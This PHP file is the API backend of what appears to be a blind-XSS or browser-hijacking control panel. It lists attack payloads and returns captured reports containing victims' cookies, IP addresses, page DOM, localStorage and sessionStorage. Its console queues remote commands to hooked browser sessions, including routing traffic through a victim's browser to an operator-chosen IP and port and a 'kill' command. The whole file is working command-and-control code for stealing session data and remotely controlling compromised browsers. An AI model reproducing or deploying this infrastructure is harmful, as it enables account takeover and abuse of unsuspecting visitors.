<?php
declare(strict_types=1);
require_once __DIR__ . '/config.php';
require_once __DIR__ . '/lib/store.php';
require_once __DIR__ . '/lib/auth.php';
require_once __DIR__ . '/lib/api_keys.php';
require_once __DIR__ . '/lib/api_scope.php';
require_once __DIR__ . '/lib/api_console.php';
boot();
panel_guard();

$header = (string) ($_SERVER['HTTP_AUTHORIZATION'] ?? '');
if (!preg_match('/^Bearer\s+([A-Za-z0-9._~-]+)$/i', $header, $m)) {
    json_response(['error' => 'unauthorized'], 401);
}

$key = api_key_find_by_token($m[1]);
if ($key === null) {
    json_response(['error' => 'invalid_token'], 401);
}
$user = users_store()->find((string) ($key['user_id'] ?? ''));
if ($user === null) {
    json_response(['error' => 'invalid_token'], 401);
}

$surface = (string) ($_GET['surface'] ?? 'me');
if ($surface === 'me') {
    json_response([
        'id' => (string) ($user['id'] ?? ''),
        'username' => (string) ($user['username'] ?? ''),
        'display_name' => user_display_name($user),
        'is_admin' => is_admin($user),
    ]);
}

if ($surface === 'payloads') {
    $rows = [];
    foreach (api_payloads_for_user($user, payloads_store()->all()) as $p) {
        $rows[] = [
            'id' => (string) ($p['id'] ?? ''),
            'name' => (string) ($p['name'] ?? ''),
            'description' => (string) ($p['description'] ?? ''),
            'slug' => (string) ($p['slug'] ?? ''),
            'active' => !empty($p['active']),
            'filters' => $p['filters'] ?? ['allow' => [], 'deny' => []],
            'owner_id' => (string) ($p['owner_id'] ?? ''),
            'created_at' => (string) ($p['created_at'] ?? ''),
        ];
    }
    usort($rows, static fn (array $a, array $b): int => strcmp((string) ($b['created_at'] ?? ''), (string) ($a['created_at'] ?? '')));
    json_response(['data' => $rows]);
}

if ($surface === 'reports') {
    $limit = (int) ($_GET['limit'] ?? 50);
    $limit = max(1, min(200, $limit));
    $reports = api_reports_for_user($user, reports_store()->all());
    if (isset($_GET['payload'])) {
        $pid = (string) $_GET['payload'];
        $reports = array_values(array_filter($reports, static fn (array $r): bool => (string) ($r['pid'] ?? '') === $pid));
    }
    usort($reports, static fn (array $a, array $b): int => strcmp((string) ($b['at'] ?? ''), (string) ($a['at'] ?? '')));
    $full = ($_GET['full'] ?? '') === '1';
    $out = [];
    foreach (array_slice($reports, 0, $limit) as $r) {
        $item = [
            'id' => (string) ($r['id'] ?? ''),
            'pid' => (string) ($r['pid'] ?? ''),
            'url' => (string) ($r['url'] ?? ''),
            'referer' => (string) ($r['referer'] ?? ''),
            'ua' => (string) ($r['ua'] ?? ''),
            'ip' => (string) ($r['ip'] ?? ''),
            'title' => (string) ($r['title'] ?? ''),
            'at' => (string) ($r['at'] ?? ''),
            'cookies' => (string) ($r['cookies'] ?? ''),
            'owner_id' => (string) ($r['owner_id'] ?? ''),
        ];
        if ($full) {
            $item['dom'] = (string) ($r['dom'] ?? '');
            $item['ls'] = json_decode((string) ($r['ls'] ?? ''), true);
            $item['ss'] = json_decode((string) ($r['ss'] ?? ''), true);
        }
        $out[] = $item;
    }
    json_response(['data' => $out]);
}

if ($surface === 'sessions') {
    $clientId = preg_replace('/[^a-z0-9_-]/i', '', substr((string) ($_GET['client_id'] ?? ''), 0, 32));
    if ($clientId === '') {
        json_response(['error' => 'client_id_required'], 400);
    }
    $origin = isset($_GET['origin']) ? trim((string) $_GET['origin']) : null;
    $payloadSlug = isset($_GET['payload']) ? trim((string) $_GET['payload']) : null;
    $matches = api_sessions_for_client($user, $clientId, reports_store()->all(), $origin, $payloadSlug);
    if ($matches === []) {
        json_response(['data' => []]);
    }
    json_response(['data' => api_session_rows($matches, $clientId, session_queue_read($clientId))]);
}

if ($surface === 'console') {
    if (($_SERVER['REQUEST_METHOD'] ?? 'GET') !== 'POST') {
        json_response(['error' => 'method_not_allowed'], 405);
    }
    $clientId = preg_replace('/[^a-z0-9_-]/i', '', substr((string) ($_GET['client_id'] ?? ''), 0, 32));
    if ($clientId === '') {
        json_response(['error' => 'client_id_required'], 400);
    }
    $action = (string) ($_GET['action'] ?? '');
    $matches = api_sessions_for_client($user, $clientId, reports_store()->all());
    if ($matches === []) {
        json_response(['error' => 'session_not_found'], 404);
    }
    $targetPid = (string) ($matches[0]['pid'] ?? '');

    if ($action === 'proxy') {
        $body = json_decode((string) file_get_contents('php://input'), true);
        if (!is_array($body)) {
            json_response(['error' => 'invalid_json'], 400);
        }
        $ipport = api_console_ipport((string) ($body['ipport'] ?? ''));
        if ($ipport === null) {
            json_response(['error' => 'invalid_ipport'], 422);
        }
        $passorigin = !empty($body['passorigin']);
        $autoreconnect = !empty($body['autoreconnect']);
        foreach (api_console_proxy_commands($ipport, $passorigin, $autoreconnect) as $command) {
            session_queue_push($clientId, $targetPid, $command);
        }
        json_response(['data' => [
            'queued' => true,
            'ipport' => $ipport,
            'passorigin' => $passorigin,
            'autoreconnect' => $autoreconnect,
            'message' => sprintf('Proxy connect queued for %s on %s', $clientId, $ipport),
        ]]);
    }

    if ($action === 'kill') {
        foreach (api_console_kill_commands() as $command) {
            session_queue_push($clientId, $targetPid, $command);
        }
        json_response(['data' => ['queued' => true, 'message' => 'Kill (rac_stop) queued']]);
    }

    json_response(['error' => 'unknown_action'], 400);
}

json_response(['error' => 'unknown_surface'], 404);